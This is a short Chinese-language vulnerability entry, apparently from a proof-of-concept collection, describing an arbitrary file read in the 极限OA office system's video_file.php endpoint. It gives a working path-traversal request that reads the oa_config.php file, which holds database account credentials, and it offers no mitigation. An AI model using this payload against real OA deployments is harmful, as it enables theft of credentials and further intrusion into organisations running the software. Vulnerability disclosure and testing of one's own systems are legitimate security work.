## 极限OA接口video_file.php存在任意文件读取漏洞

极限OA video_file.php 处存在任意文件读取，攻击者可以从其中获取网站路径和数据库账号密码等敏感信息进一步攻击。

## poc

```
/general/mytable/intel_view/video_file.php?MEDIA_DIR=../../../inc/&MEDIA_NAME=oa_config.php 
```

![image-20240621191009647](images/eIodT202406211910698.png)